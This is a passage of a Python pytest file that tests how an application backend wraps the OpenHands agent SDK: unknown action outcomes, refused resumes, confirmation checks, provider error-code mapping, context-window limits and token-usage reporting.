    llm = LLM(model="openai/synthetic")
    with pytest.raises(ActionOutcomeIntegrityError):
        llm._validate_chat_response(
            response,
            use_mock_tools=True,
            formatted_messages=[],
            cc_tools=[{"type": "function", "function": {"name": "inspect"}}],
            add_security_risk_prediction=False,
        )


def test_inline_tool_errors_allow_label_reuse_in_new_responses(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(LLMResponse, "id", property(lambda _: "same-provider-response-id"))
    llm = TestLLM.from_messages(
        [
            _tool_message(("call-1", "first"), ("call-2", "second")),
            _tool_message(("call-1", "third")),
        ]
    )
    conversation = cast(
        LocalConversation,
        _conversation_factory(tmp_path, llm, tools=[])(lambda _: None, lambda _: None),
    )
    try:
        cast(BaseConversation, conversation).send_message("Inspect synthetic data")
        for _ in range(2):
            conversation.agent.step(conversation, conversation._on_event)
        branch = conversation.state.active_branch()
        actions = [e for e in branch if isinstance(e, ActionEvent)]
        assert [e.starts_response for e in actions] == [True, False, True]
        assert len([e for e in branch if isinstance(e, AgentErrorEvent)]) == 3
        assert ConversationState.get_unmatched_actions(branch) == []
    finally:
        conversation.close()


def test_persisted_batch_with_duplicate_ids_cannot_resume_pending_tools() -> None:
    from openhands.sdk.context.view.observation_disposition import ActionOutcomeIntegrityError

    first = _terminal_action_event("first", "reused", "first")
    second = _terminal_action_event("second", "reused", "second").model_copy(
        update={"llm_response_id": first.llm_response_id}
    )
    with pytest.raises(ActionOutcomeIntegrityError):
        ConversationState.get_unmatched_actions([first, second])
    invalid = first.model_copy(update={"action": None})
    parse_error = AgentErrorEvent(
        action_id=invalid.id,
        tool_name=invalid.tool_name,
        tool_call_id=invalid.tool_call_id,
        error="Invalid tool arguments",
    )
    with pytest.raises(ActionOutcomeIntegrityError):
        ConversationState.get_unmatched_actions([invalid, parse_error, second])
    # A provider can reuse both identifiers. A recorded response boundary proves
    # this is a fresh call even after an inline argument error.
    fresh = second.model_copy(update={"starts_response": True})
    assert ConversationState.get_unmatched_actions([invalid, parse_error, fresh]) == [fresh]


def test_interrupted_orphan_has_unknown_effect_and_skipped_tool_keeps_its_outcome(
    tmp_path: Path,
) -> None:
    from openhands.sdk.agent.parallel_executor import ParallelToolExecutor

    llm = TestLLM.from_messages([])
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    try:
        conversation = cast(LocalConversation, backend._get_conversation())
        cast(BaseConversation, conversation).send_message("Inspect synthetic data")
        first = _terminal_action_event("skipped", "first", "first")
        second = _terminal_action_event("in-flight", "second", "second")
        with conversation.state:
            conversation._on_event(first)
            conversation._on_event(second)
            for event in ParallelToolExecutor._cancelled_error(first):
                conversation._on_event(event)
        inferred = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        inferred_error = next(
            event
            for event in inferred
            if isinstance(event, BackendErrorEvent)
            and event.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
        )
        assert inferred_error.action_id == second.id
        with conversation.state:
            conversation._emit_orphaned_action_errors()
        native = [e for e in conversation.state.active_branch() if isinstance(e, AgentErrorEvent)]
        assert [(e.action_id, e.recovery_reason) for e in native] == [
            (first.id, None),
            (second.id, "interrupted"),
        ]
        assert native[0].classification is not None
        assert native[0].classification.retryable
        assert native[1].classification == ErrorClassification(
            kind=FailureKind.INTERNAL, retryable=False
        )
        events = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert [
            e
            for e in events
            if isinstance(e, BackendErrorEvent)
            and e.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
        ] == [inferred_error]
        known = frozenset(e.source_event_id for e in inferred if e.source_event_id is not None)
        assert not any(
            isinstance(e, BackendErrorEvent)
            for e in backend.reconcile(session_id="session-1", known_source_event_ids=known)
        )
        assert [
            e.tool_execution.action_id for e in events if isinstance(e, BackendToolExecutionEvent)
        ] == [first.id]
        refusal = backend.resume(session_id="session-1")[0]
        assert isinstance(refusal, BackendErrorEvent)
        assert refusal.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
        assert llm.call_count == 0
    finally:
        backend.close()


def test_reopened_duplicate_response_refuses_submit_and_resume(tmp_path: Path) -> None:
    first = _terminal_action_event("first", "same", "pwd")
    second = _terminal_action_event("second", "same", "pwd").model_copy(
        update={"llm_response_id": first.llm_response_id}
    )
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    state.events = (first, second)
    state.execution_status = ConversationExecutionStatus.PAUSED
    conversation.state = state
    backend = _backend(tmp_path, cast(ConversationFactory, lambda *_: conversation))
    try:
        refused = (BackendErrorEvent(error_code=BackendErrorCode.AGENT_OUTCOME_UNKNOWN),)
        assert backend.resume(session_id="session-1") == refused
        assert backend.submit_turn(session_id="session-1", prompt="Continue") == refused
        assert conversation.messages == []
        assert not conversation.started.is_set()
    finally:
        backend.close()


def test_strict_binding_rejects_disagreement_between_stored_wire_ids() -> None:
    from openhands.sdk.context.view.observation_disposition import ActionOutcomeIntegrityError

    action = _terminal_action_event("action-1", "assistant-id", "pwd")
    action = action.model_copy(update={"tool_call_id": "result-id"})
    outcome = ObservationEvent(
        action_id=action.id,
        tool_name=action.tool_name,
        tool_call_id=action.tool_call_id,
        observation=TerminalObservation(command="pwd", exit_code=0),
    )
    with pytest.raises(ActionOutcomeIntegrityError):
        ConversationState.get_unmatched_actions([action, outcome])


@pytest.mark.parametrize("forged_tracker_payload", [False, True])
def test_task_plan_from_terminal_action_reports_history_integrity(
    tmp_path: Path, forged_tracker_payload: bool
) -> None:
    action = _terminal_action_event("action-1", "call-1", "pwd")
    if forged_tracker_payload:
        action = action.model_copy(
            update={"action": TaskTrackerAction(command="view", task_list=[])}
        )
    outcome = ObservationEvent(
        action_id=action.id,
        tool_call_id=action.tool_call_id,
        tool_name=action.tool_name,
        observation=TaskTrackerObservation(command="view", task_list=[]),
    )
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    state.events = (action, outcome)
    conversation.state = state
    backend = _backend(tmp_path, cast(ConversationFactory, lambda *_: conversation))
    try:
        events = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert len(events) == 1
        assert isinstance(events[0], BackendErrorEvent)
        assert events[0].error_code == BackendErrorCode.AGENT_OUTCOME_UNKNOWN
        assert backend.submit_turn(session_id="session-1", prompt="Continue") == (
            BackendErrorEvent(error_code=BackendErrorCode.AGENT_OUTCOME_UNKNOWN),
        )
        assert backend.resume(session_id="session-1") == (
            BackendErrorEvent(error_code=BackendErrorCode.AGENT_OUTCOME_UNKNOWN),
        )
        assert not conversation.started.is_set()
    finally:
        backend.close()


def test_late_error_with_reused_label_does_not_settle_the_new_action() -> None:
    from openhands.sdk.context.view.observation_disposition import ActionOutcomeIntegrityError

    first = _terminal_action_event("action-1", "toolu_01", "printf first")
    second = _terminal_action_event("action-2", "toolu_01", "printf second")
    result = ObservationEvent(
        tool_name=first.tool_name,
        tool_call_id=first.tool_call_id,
        action_id=first.id,
        observation=TerminalObservation(command="printf first", exit_code=0),
    )
    late_error = AgentErrorEvent(
        tool_name=first.tool_name,
        tool_call_id=first.tool_call_id,
        action_id=first.id,
        error="Late outcome for the first action",
    )

    assert ConversationState.get_unmatched_actions([first, result, second, late_error]) == [second]
    legacy_error = late_error.model_copy(update={"action_id": None})
    with pytest.raises(ActionOutcomeIntegrityError):
        ConversationState.get_unmatched_actions([first, result, second, legacy_error])


def test_persisted_user_rejection_reconstructs_denied_confirmation(
    tmp_path: Path,
) -> None:
    action = _terminal_action_event("action-1", "call-1", "printf rejected")
    rejection = UserRejectObservation(
        id="rejection-1",
        tool_name="terminal",
        tool_call_id=action.tool_call_id,
        action_id=action.id,
    )
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    state.execution_status = ConversationExecutionStatus.FINISHED
    state.events = (action, rejection)
    conversation.state = state
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )
    resolutions = [
        event for event in events if isinstance(event, BackendConfirmationResolutionEvent)
    ]

    assert len(resolutions) == 1
    assert resolutions[0].tool_call.tool_call_id == action.id
    assert not resolutions[0].approved
    backend.close()


def test_confirmation_groups_are_published_only_after_native_execution_settles(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    conversation.state = state
    state.execution_status = ConversationExecutionStatus.WAITING_FOR_CONFIRMATION
    first = _terminal_action_event("action-1", "call-1", "printf first")
    second = _terminal_action_event("action-2", "call-2", "printf second")
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )
    seen: set[str] = set()
    try:
        backend._execution_active = True
        for branch in ((first,), (first, second)):
            state.events = branch
            events = backend.reconcile(
                session_id="session-1", known_source_event_ids=frozenset(seen)
            )
            assert not any(isinstance(event, BackendConfirmationRequestEvent) for event in events)
            assert all(
                event.lifecycle == BackendLifecycle.RUNNING
                for event in events
                if isinstance(event, BackendLifecycleEvent)
            )
            seen.update(event.source_event_id for event in events if event.source_event_id)
        backend._execution_active = False
        events = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset(seen))
        requests = [event for event in events if isinstance(event, BackendConfirmationRequestEvent)]
        assert len(requests) == 2
        assert len({event.action_group_id for event in requests}) == 1
        assert {event.tool_call.tool_call_id for event in requests} == {
            first.id,
            second.id,
        }
    finally:
        backend._execution_active = False
        backend.close()


def test_native_confirmation_rechecks_arguments_when_identifiers_are_reused(tmp_path: Path) -> None:
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    conversation.state = state
    state.execution_status = ConversationExecutionStatus.WAITING_FOR_CONFIRMATION
    state.events = (_terminal_action_event("action-1", "call-1", "printf reviewed"),)
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )
    try:
        reviewed = backend.pending_action_group(session_id="session-1")
        assert reviewed is not None
        state.events = (_terminal_action_event("action-1", "call-1", "printf substituted"),)
        result = backend.resolve_confirmation(
            session_id="session-1", action_group_id=reviewed.group_id, approved=True
        )
        assert len(result) == 1
        assert isinstance(result[0], BackendErrorEvent)
        assert result[0].error_code == BackendErrorCode.INVALID_STATE
        assert not conversation.started.is_set()
        assert state.execution_status == ConversationExecutionStatus.WAITING_FOR_CONFIRMATION
    finally:
        backend.close()


def test_openhands_adapter_uses_typed_public_state_only() -> None:
    source = inspect.getsource(openhands_sdk_module)

    assert "type(event).__name__" not in source
    assert "getattr(" not in source
    assert "restore_pending" not in source
    assert "self._pending" not in source
    assert "self._captured" not in source


def test_openhands_status_mappings_are_exhaustive_and_fail_closed() -> None:
    assert {status: _backend_lifecycle(status) for status in ConversationExecutionStatus} == {
        ConversationExecutionStatus.IDLE: BackendLifecycle.IDLE,
        ConversationExecutionStatus.RUNNING: BackendLifecycle.RUNNING,
        ConversationExecutionStatus.PAUSED: BackendLifecycle.PAUSED,
        ConversationExecutionStatus.WAITING_FOR_CONFIRMATION: (
            BackendLifecycle.WAITING_FOR_CONFIRMATION
        ),
        ConversationExecutionStatus.FINISHED: BackendLifecycle.FINISHED,
        ConversationExecutionStatus.ERROR: BackendLifecycle.ERROR,
        ConversationExecutionStatus.STUCK: BackendLifecycle.ERROR,
        ConversationExecutionStatus.DELETING: BackendLifecycle.ERROR,
    }
    assert _backend_lifecycle(cast(ConversationExecutionStatus, object())) == (
        BackendLifecycle.ERROR
    )
    assert {status: _task_status(status) for status in ("todo", "in_progress", "done")} == {
        "todo": BackendTaskStatus.TODO,
        "in_progress": BackendTaskStatus.IN_PROGRESS,
        "done": BackendTaskStatus.DONE,
    }
    assert _task_status("unknown-upstream-status") == BackendTaskStatus.TODO


def test_public_conversation_state_projects_a_content_safe_error(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    conversation.state.execution_status = ConversationExecutionStatus.ERROR
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert any(
        isinstance(event, BackendErrorEvent)
        and event.error_code == BackendErrorCode.CONVERSATION_STOPPED
        for event in events
    )
    backend.close()


@pytest.mark.parametrize(
    ("code", "detail", "expected"),
    [
        (
            "OpenAIError",
            "Incorrect API key provided",
            BackendErrorCode.PROVIDER_AUTHENTICATION_FAILED,
        ),
        (
            "LLMBadRequestError",
            "Budget has been exceeded",
            BackendErrorCode.PROVIDER_QUOTA_EXHAUSTED,
        ),
        (
            "APIError",
            "Key not allowed to access model",
            BackendErrorCode.MODEL_CONFIGURATION_INVALID,
        ),
        (
            "APIError",
            "The requested model 'model-b' is not available for this API key, or the model name "
            "is invalid. Check the models available to you and try again.",
            BackendErrorCode.MODEL_CONFIGURATION_INVALID,
        ),
        (
            "APIError",
            """Error code: 403 - {"error":{"type":"key_model_access_denied","code":"403"}}""",
            BackendErrorCode.MODEL_CONFIGURATION_INVALID,
        ),
        ("LLMBadRequestError", "Invalid parameter", BackendErrorCode.MODEL_CONFIGURATION_INVALID),
    ],
)
def test_typed_conversation_error_replaces_generic_stopped_state(
    tmp_path: Path,
    code: str,
    detail: str,
    expected: BackendErrorCode,
) -> None:
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    state.execution_status = ConversationExecutionStatus.ERROR
    state.events = (
        ConversationErrorEvent(
            id="provider-error",
            source="environment",
            code=code,
            detail=f"{detail}: private-provider-detail",
        ),
    )
    conversation.state = state
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    errors = [event for event in events if isinstance(event, BackendErrorEvent)]
    assert [event.error_code for event in errors] == [expected]
    assert "private-provider-detail" not in repr(events)
    backend.close()


@pytest.mark.parametrize(
    ("kind", "retryable", "expected"),
    [
        (FailureKind.AUTH, False, BackendErrorCode.PROVIDER_AUTHENTICATION_FAILED),
        (FailureKind.QUOTA, False, BackendErrorCode.PROVIDER_QUOTA_EXHAUSTED),
        (FailureKind.RATE_LIMIT, True, BackendErrorCode.PROVIDER_RATE_LIMITED),
        (FailureKind.CONFIG, False, BackendErrorCode.MODEL_CONFIGURATION_INVALID),
        (FailureKind.TRANSIENT, True, BackendErrorCode.PROVIDER_UNAVAILABLE),
        (FailureKind.AGENT_ACTION, True, BackendErrorCode.ACTION_FAILED),
        (FailureKind.AGENT_ACTION, False, BackendErrorCode.CONVERSATION_STOPPED),
        (FailureKind.INTERNAL, False, BackendErrorCode.WORKER_STOPPED),
        (FailureKind.UNKNOWN, False, BackendErrorCode.UNKNOWN),
    ],
)
def test_openhands_failure_classification_maps_to_stable_diagnostics(
    kind: FailureKind,
    retryable: bool,
    expected: BackendErrorCode,
) -> None:
    classification = ErrorClassification(kind=kind, retryable=retryable)

    assert classified_error_code(classification, fallback=BackendErrorCode.UNKNOWN) == expected


@pytest.mark.parametrize(
    "status",
    [
        ConversationExecutionStatus.IDLE,
        ConversationExecutionStatus.PAUSED,
        ConversationExecutionStatus.FINISHED,
        ConversationExecutionStatus.ERROR,
        ConversationExecutionStatus.STUCK,
        ConversationExecutionStatus.DELETING,
    ],
)
def test_inactive_conversation_with_unmatched_actions_has_unknown_outcome(
    tmp_path: Path,
    status: ConversationExecutionStatus,
) -> None:
    conversation = _ControlledConversation()
    conversation.state = _BranchState(conversation.id)
    conversation.state.execution_status = status
    conversation.state.events = (
        _terminal_action_event("uncertain-action", "uncertain-call", "touch output.txt"),
    )
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert any(
        isinstance(event, BackendErrorEvent)
        and event.error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
        for event in events
    )
    backend.close()


def test_pause_with_unmatched_action_refuses_resume_and_redispatch(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    conversation = _ControlledConversation()
    conversation.state = _BranchState(conversation.id)
    conversation.state.execution_status = ConversationExecutionStatus.PAUSED
    conversation.state.events = (
        _terminal_action_event("paused-action", "paused-call", "touch output.txt"),
    )
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    backend._run_cancelled.set()

    def unexpected_run(**_kwargs: object) -> bool:
        pytest.fail("An action with unknown outcome must not be redispatched")

    monkeypatch.setattr(backend, "_start_run", unexpected_run)
    paused_events = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert any(
        isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.ERROR
        for event in paused_events
    )
    assert [event for event in paused_events if isinstance(event, BackendErrorEvent)] == [
        BackendErrorEvent(
            error_code=BackendErrorCode.ACTION_OUTCOME_UNKNOWN,
            action_id="paused-action",
            source_event_id="openhands-state:paused-action:interrupted-action",
        )
    ]
    refusal = (BackendErrorEvent(error_code=BackendErrorCode.ACTION_OUTCOME_UNKNOWN),)
    assert backend.resume(session_id="session-1") == refusal
    assert backend.resume(session_id="session-1") == refusal
    assert backend.submit_turn(session_id="session-1", prompt="Do not continue") == refusal
    assert conversation.messages == []
    backend.close()


def test_interrupted_finish_keeps_generic_unknown_outcome(tmp_path: Path) -> None:
    conversation = _ControlledConversation()
    conversation.state = _BranchState(conversation.id)
    conversation.state.execution_status = ConversationExecutionStatus.PAUSED
    action, _ = _finish_event_pair()
    conversation.state.events = (
        action,
        AgentErrorEvent(
            action_id=action.id,
            tool_name=action.tool_name,
            tool_call_id=action.tool_call_id,
            recovery_reason="interrupted",
            error="Synthetic interruption",
        ),
    )
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )

    events = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())

    errors = [event for event in events if isinstance(event, BackendErrorEvent)]
    assert len(errors) == 1
    assert errors[0].error_code == BackendErrorCode.ACTION_OUTCOME_UNKNOWN
    assert errors[0].action_id is None
    backend.close()


def test_real_sdk_result_context_uses_native_message_and_run(tmp_path: Path) -> None:
    llm = TestLLM.from_messages([_assistant_message("Result received.")])
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))
    content = '{"kind":"outside-result","content":{"aggregate":7}}'
    try:
        immediate = backend.submit_context(session_id="session-1", content=content)
        assert isinstance(immediate[0], BackendLifecycleEvent)
        _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
        conversation = backend._get_conversation()
        messages = [
            event
            for event in conversation.state.events
            if isinstance(event, MessageEvent) and event.source == "user"
        ]
        assert len(messages) == 1
        assert messages[0].sender == "outside-result"
        assert messages[0].llm_message.content == [TextContent(text=content)]
        assert llm.call_count == 1
    finally:
        backend.close()


def test_real_sdk_test_llm_turn_runs_in_background_and_reconciles_once(
    tmp_path: Path,
) -> None:
    llm = TestLLM.from_messages([_assistant_message("Analysis complete.")])
    backend = _backend(tmp_path, _conversation_factory(tmp_path, llm, tools=[]))

    immediate = backend.submit_turn(session_id="session-1", prompt="Analyze synthetic data")

    assert isinstance(immediate[0], BackendLifecycleEvent)
    assert immediate[0].lifecycle == BackendLifecycle.RUNNING
    events = _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
    messages = [event.message for event in events if isinstance(event, BackendAgentMessageEvent)]
    assert messages == ["Analysis complete."]
    assert llm.call_count == 1
    source_ids = frozenset(
        event.source_event_id for event in events if event.source_event_id is not None
    )
    assert (
        backend.reconcile(
            session_id="session-1",
            known_source_event_ids=source_ids,
        )
        == ()
    )
    backend.close()


@pytest.mark.parametrize(
    ("max_input_tokens", "sdk_limit", "admitted"),
    [
        (16_384, None, False),
        (24_576, None, True),
        (32_768, None, True),
        (None, 16_384, False),
        (None, 32_768, True),
        (None, None, False),
    ],
)
def test_fixed_prompt_admission_uses_configured_or_resolved_input_limit(
    tmp_path: Path, max_input_tokens: int | None, sdk_limit: int | None, admitted: bool
) -> None:
    # The protected prompt includes the tools and the first researcher request.
    services = [
        ClientToolSpec(
            name=f"catalog__synthetic_{index}",
            description="Return one synthetic catalog record. " * 300,
            parameters={
                "type": "object",
                "properties": {"identifier": {"type": "string", "description": "Record."}},
                "required": ["identifier"],
            },
        )
        for index in range(6)
    ]
    llm = TestLLM.from_messages(
        [_assistant_message("Analysis complete.")], max_input_tokens=sdk_limit
    )
    profile = _local_profile(max_input_tokens=max_input_tokens, max_output_tokens=1_024)

    def factory(
        callback: Callable[[OpenHandsEvent], None],
        token_callback: Callable[[LLMStreamChunk], None],
    ) -> BaseConversation:
        workspace = tmp_path / "workspace"
        return LocalConversation(
            agent=backend._build_agent(llm, skills=[], workspace=workspace),
            workspace=workspace,
            persistence_dir=tmp_path / "openhands",
            client_tools=services,
            callbacks=[callback],
            token_callbacks=[token_callback],
            visualizer=None,
            delete_on_close=False,
        )

    backend = OpenHandsSdkBackend(
        profile=profile,
        workspace=tmp_path / "workspace",
        persistence_dir=tmp_path / "openhands",
        conversation_key="fixed-prompt",
        env={},
        conversation_factory=factory,
    )
    try:
        conversation = backend._get_conversation()
        immediate = backend.submit_turn(session_id="session-1", prompt="Analyze synthetic data")
        # Condensation keeps the system prompt with its tool schemas and the first message.
        kept = [
            event
            for event in cast(LocalConversation, conversation).state.events
            if isinstance(event, LLMConvertibleEvent)
        ][:2]
        assert [type(event) for event in kept] == [SystemPromptEvent, MessageEvent]
        fixed = get_total_token_count(kept, llm)
        limit = _context_condenser_settings(profile).max_tokens
        if max_input_tokens is None:
            assert limit is None
            assert llm.effective_max_input_tokens == sdk_limit
            limit = sdk_limit
        else:
            assert limit == max_input_tokens
        assert (limit is not None and fixed + 2_048 <= limit) is admitted
        if not admitted:
            error = (
                BackendErrorCode.MODEL_CONFIGURATION_INVALID
                if limit is None
                else BackendErrorCode.MODEL_INPUT_WINDOW_TOO_SMALL
            )
            assert immediate == (BackendErrorEvent(error_code=error),)
            assert llm.call_count == 0
            assert not backend._run_active()
            # The session stays refused; a later message starts no run either.
            assert backend.submit_turn(session_id="session-1", prompt="Try again") == immediate
            assert backend.resume(session_id="session-1") == immediate
            assert llm.call_count == 0
            return
        assert isinstance(immediate[0], BackendLifecycleEvent)
        _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
        assert llm.call_count == 1
    finally:
        backend.close()


def test_child_completion_during_usage_projection_uses_one_snapshot(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    agent = Metrics(model_name="agent")
    agent.add_token_usage(100, 20, 0, 0, 32_768, "agent-response")
    child = Metrics(model_name="child")
    child.add_token_usage(11, 7, 0, 0, 32_768, "child-response")
    stats = ConversationStats(usage_to_metrics={"agent": agent})
    state = cast(ConversationState, SimpleNamespace(stats=stats))
    merge = Metrics.merge

    def complete_child(total: Metrics, other: Metrics) -> None:
        stats.usage_to_metrics["task:child"] = child
        merge(total, other)

    monkeypatch.setattr(Metrics, "merge", complete_child)
    first = {usage.usage_id: usage for usage in _usage(state)}
    assert set(first) == {"total", "agent"}
    assert first["total"].prompt_tokens == first["agent"].prompt_tokens == 100
    second = {usage.usage_id: usage for usage in _usage(state)}
    assert set(second) == {"total", "agent", "task:child"}
    assert second["total"].prompt_tokens == 111
    assert second["total"].completion_tokens == 27
    assert second["total"].call_count == 2


def test_admitted_session_checks_a_smaller_sdk_limit_before_model_io(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    llm = TestLLM.from_messages([_assistant_message("The model must not be called.")])
    input_limit = 32_768

    async def resolve_smaller_limit(_current: TestLLM) -> None:
        nonlocal input_limit
        input_limit = 2_048

    monkeypatch.setattr(TestLLM, "effective_max_input_tokens", property(lambda _: input_limit))
    monkeypatch.setattr(TestLLM, "aresolve_runtime_metadata", resolve_smaller_limit)

    def factory(
        callback: Callable[[OpenHandsEvent], None],
        tokens: Callable[[LLMStreamChunk], None],
    ) -> BaseConversation:
        workspace = tmp_path / "workspace"
        return LocalConversation(
            agent=backend._build_agent(llm, skills=[], workspace=workspace),
            workspace=workspace,
            callbacks=[callback],
            token_callbacks=[tokens],
            visualizer=None,
        )

    backend = _backend(tmp_path, factory)
    try:
        immediate = backend.submit_turn(session_id="session-1", prompt="Review the evidence.")
        assert isinstance(immediate[0], BackendLifecycleEvent)
        assert backend.wait_for_idle(10)
        observed = backend.reconcile(session_id="session-1", known_source_event_ids=frozenset())
        assert any(
            isinstance(event, BackendErrorEvent)
            and event.error_code == BackendErrorCode.MODEL_INPUT_WINDOW_TOO_SMALL
            for event in observed
        )
        assert llm.call_count == 0
    finally:
        backend.close()


@pytest.mark.parametrize("asynchronous", [False, True])
@pytest.mark.parametrize("responses_api", [False, True])
@pytest.mark.parametrize("refreshed_limit", [2_048, 16_384], ids=["fixed-prefix", "full-view"])
def test_request_rechecks_context_after_final_route_refresh(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    asynchronous: bool,
    responses_api: bool,
    refreshed_limit: int,
) -> None:
    from openhands.sdk.context.condenser.llm_summarizing_condenser import (
        LLMSummarizingCondenser,
        RetainedContextBudgetError,
    )

    llm = LLM(model="openai/synthetic", api_mode="responses" if responses_api else "chat")
    refreshes = 0

    def refresh(current: LLM) -> None:
        nonlocal refreshes
        refreshes += 1
        current._effective_max_input_tokens = 32_768 if refreshes == 1 else refreshed_limit

    async def arefresh(current: LLM) -> None:
        refresh(current)

    def unexpected_request(*_args: object, **_kwargs: object) -> None:
        pytest.fail("The SDK prepared a provider request with an insufficient input window")

    monkeypatch.setattr(LLM, "resolve_runtime_metadata", refresh)
    monkeypatch.setattr(LLM, "aresolve_runtime_metadata", arefresh)
    monkeypatch.setattr(
        LLM,
        "get_token_count",
        lambda _llm, messages, **_: (
            20_000
            if any("latest evidence" in str(message.content) for message in messages)
            else 256
        ),
    )
    monkeypatch.setattr(LLM, "_prepare_completion_params", unexpected_request)
    monkeypatch.setattr(LLM, "_aprepare_completion_params", unexpected_request)
    monkeypatch.setattr(LLM, "_prepare_responses_params", unexpected_request)
    monkeypatch.setattr(LLM, "_aprepare_responses_params", unexpected_request)

    conversation = LocalConversation(
        agent=Agent(
            llm=llm,
            tools=[],
            condenser=LLMSummarizingCondenser(llm=llm, retained_tail_reserve=2_048),
        ),
        workspace=tmp_path,
        visualizer=None,
    )
    try:
        base = cast(BaseConversation, conversation)
        base.send_message("Review the evidence.")
        base.send_message("Use the latest evidence and finish the review.")
        with pytest.raises(RetainedContextBudgetError):
            _step_once(conversation, conversation._on_event, asynchronous=asynchronous)
        assert refreshes == 2
    finally:
        conversation.close()


def test_usage_is_reported_as_total_agent_and_condenser_metrics() -> None:
    agent_metrics = Metrics(model_name="agent-model")
    agent_metrics.add_token_usage(100, 20, 5, 2, 32_768, "agent-response")
    condenser_metrics = Metrics(model_name="condenser-model")
    condenser_metrics.add_token_usage(40, 10, 0, 0, 32_768, "condenser-response")
    state = cast(
        ConversationState,
        SimpleNamespace(
            stats=ConversationStats(
                usage_to_metrics={
                    "agent": agent_metrics,
                    "condenser": condenser_metrics,
                }
            )
        ),
    )

    usages = {usage.usage_id: usage for usage in _usage(state)}

    assert set(usages) == {"total", "agent", "condenser"}
    assert usages["total"].call_count == 2
    assert usages["total"].prompt_tokens == 140
    assert usages["agent"].completion_tokens == 20
    assert usages["condenser"].completion_tokens == 10

    first_source = _usage_source_event_id("anchor", usages["agent"])
    assert first_source == _usage_source_event_id("anchor", usages["agent"])
    changed = replace(
        usages["agent"],
        completion_tokens=usages["agent"].completion_tokens + 1,
    )
    assert _usage_source_event_id("anchor", changed) != first_source


def test_usage_is_transient_during_execution_and_durable_at_the_run_boundary(
    tmp_path: Path,
) -> None:
    conversation = _ControlledConversation()
    metrics = Metrics(model_name="agent-model")
    metrics.add_token_usage(100, 20, 0, 0, 32_768, "response-1")
    conversation.state.stats = ConversationStats(usage_to_metrics={"agent": metrics})
    conversation.state.execution_status = ConversationExecutionStatus.RUNNING
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    with backend._run_lock:
        backend._execution_active = True

    first_active = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )
    metrics.add_token_usage(40, 10, 0, 0, 32_768, "response-2")
    second_active = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert not any(isinstance(event, BackendUsageEvent) for event in first_active)
    assert not any(isinstance(event, BackendUsageEvent) for event in second_active)

    with backend._run_lock:
        backend._execution_active = False
    conversation.state.execution_status = ConversationExecutionStatus.FINISHED
    final = backend.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )
    final_usage = {
        event.usage.usage_id: event.usage for event in final if isinstance(event, BackendUsageEvent)
    }

    assert set(final_usage) == {"total", "agent"}
    assert final_usage["total"].call_count == 2
    assert final_usage["total"].prompt_tokens == 140
    assert final_usage["total"].completion_tokens == 30
    final_source_event_ids = frozenset(
        event.source_event_id for event in final if event.source_event_id is not None
    )
    assert (
        backend.reconcile(
            session_id="session-1",
            known_source_event_ids=final_source_event_ids,
        )
        == ()
    )
    backend.close()


@pytest.mark.parametrize(
    "sdk_status",
    [
        ConversationExecutionStatus.IDLE,
        ConversationExecutionStatus.PAUSED,
        ConversationExecutionStatus.ERROR,
        ConversationExecutionStatus.STUCK,
        ConversationExecutionStatus.DELETING,
    ],
)
def test_active_worker_hides_transitional_non_running_sdk_state(
    tmp_path: Path,
    sdk_status: ConversationExecutionStatus,
) -> None:
    conversation = _ControlledConversation()
    conversation.state.execution_status = sdk_status
    backend = _backend(
